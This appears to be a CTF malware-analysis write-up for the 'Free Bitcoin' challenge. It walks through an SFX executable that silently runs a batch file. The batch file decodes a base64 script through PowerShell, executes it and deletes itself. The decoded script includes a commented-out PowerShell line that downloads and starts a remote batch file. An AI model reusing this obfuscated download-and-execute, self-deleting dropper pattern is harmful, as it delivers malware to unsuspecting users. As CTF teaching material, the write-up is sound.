# Free Bitcoin 433 - Malware Analysis Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EE23A8D72FC0A7A8`
> Repository: securinets-insat/Friendly-CTF-2024
> Original path: Malware Analysis/Free Bitcoin/readme.md
> Source: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Malware%20Analysis/Free%20Bitcoin/readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Friendly CTF 2024
**Difficulty:** 

## Description

I just wanted free bitcoin. Guess I got free viruses instead. (Note: Although this is a malware analysis task, this file is totally secure and indeed try executing it. Some antiviruses will maybe flag it as a malware, but, once again, its totally secure to execute it and analyse it.)

## Concept

I just wanted free bitcoin. Guess I got free viruses instead. (Note: Although this is a malware analysis task, this file is totally secure and indeed try executing it. Some antiviruses will maybe flag it as a malware, but, once again, its totally secure to execute it and analyse it.)

## Objective

Reproduce the documented solution for Free Bitcoin 433 - Malware Analysis Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Initial Analysis
- Initial Analysis (command 2)
- Initial Analysis (command 3)

## Tools

strings, file

## Phases

### analysis: Initial Analysis

For this challenge, the players were given a .exe file. Executing it, while totally safe, will amount to nothing except displaying a picture. Running a strings command on this file will display a number of lines. Three at the end will hint to our malware file type. Looking up SFX online, we get back this Wikipedia definition: *A self-extracting archive (SFX or SEA) is a computer executable program which combines compressed data in an archive file with machine-executable code to extract the infor

```bash
;The comment below contains SFX script commands
Setup=ohNo.bat
Silent=1
```

### analysis: Initial Analysis (command 2)

For this challenge, the players were given a .exe file. Executing it, while totally safe, will amount to nothing except displaying a picture. Running a strings command on this file will display a number of lines. Three at the end will hint to our malware file type. Looking up SFX online, we get back this Wikipedia definition: *A self-extracting archive (SFX or SEA) is a computer executable program which combines compressed data in an archive file with machine-executable code to extract the infor

```bash
@echo off
setlocal

set "RandomString=QGVjaG8gb2ZmCnNldGxvY2FsIGVuYWJsZWRlbGF5ZWRleHBhbnNpb24KCnNldCBPVVRQVVRfRklMRT1tZXJkZS50eHQKc2V0IERPV05MT0FEX1VSTD1odHRwczovL1NlY3VyaW5ldHN7TWFsd2FyZXNfQXJlL2Zha2Vfc2NyaXB0LmJhdAoKZWNobyBZb3UndmUgYmVlbiBoYWNrZWQuID4gIiFPVVRQVVRfRklMRSEiCgpzdGFydCAiIiAiLlxvbGFsYS5qcGciCgo6OiBNYWxpY2lvdXMgY29kZQo6OiBwb3dlcnNoZWxsIC1Db21tYW5kICIoTmV3LU9iamVjdCBTeXN0ZW0uTmV0LldlYkNsaWVudCkuRG93bmxvYWRGaWxlKCchRE9XTkxPQURfVVJMIScsICdkb3dubG9hZGVkX3NjcmlwdC5iYXQnKSIKOjpfTm9fREpPX2tlfQo6OiBzdGFydCAvYiBkb3dubG9hZGVkX3NjcmlwdC5iYXQKOjogV2hhdCBhIGdvb2QgZGF5IHRvIGJlIGFuIGlkaW90Cgo="

for /f "delims=" %%i in ('powershell -Command "[System.Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('%RandomString%'))"') do (
    %%i
)

set "SELF_DELETING_SCRIPT=%~f0"
timeout /t 1 >nul
del /f "!SELF_DELETING_SCRIPT!" >nul 2>&1
exit
```

### analysis: Initial Analysis (command 3)

For this challenge, the players were given a .exe file. Executing it, while totally safe, will amount to nothing except displaying a picture. Running a strings command on this file will display a number of lines. Three at the end will hint to our malware file type. Looking up SFX online, we get back this Wikipedia definition: *A self-extracting archive (SFX or SEA) is a computer executable program which combines compressed data in an archive file with machine-executable code to extract the infor

```bash
@echo off
setlocal enabledelayedexpansion

set OUTPUT_FILE=merde.txt
set DOWNLOAD_URL=https://Securinets{Malwares_Are/fake_script.bat

echo You've been hacked. > "!OUTPUT_FILE!"

start "" ".\olala.jpg"

:: Malicious code
:: powershell -Command "(New-Object System.Net.WebClient).DownloadFile('!DOWNLOAD_URL!', 'downloaded_script.bat')"
::_No_DJO_ke}
:: start /b downloaded_script.bat
:: What a good day to be an idiot
```

## Source

- Repository: `securinets-insat/Friendly-CTF-2024`
- Path: `Malware Analysis/Free Bitcoin/readme.md`
- Commit: `6535e0782a956af7a1f84f227d1c63189bc73a52`
- URL: https://github.com/securinets-insat/Friendly-CTF-2024/blob/6535e0782a956af7a1f84f227d1c63189bc73a52/Malware%20Analysis/Free%20Bitcoin/readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
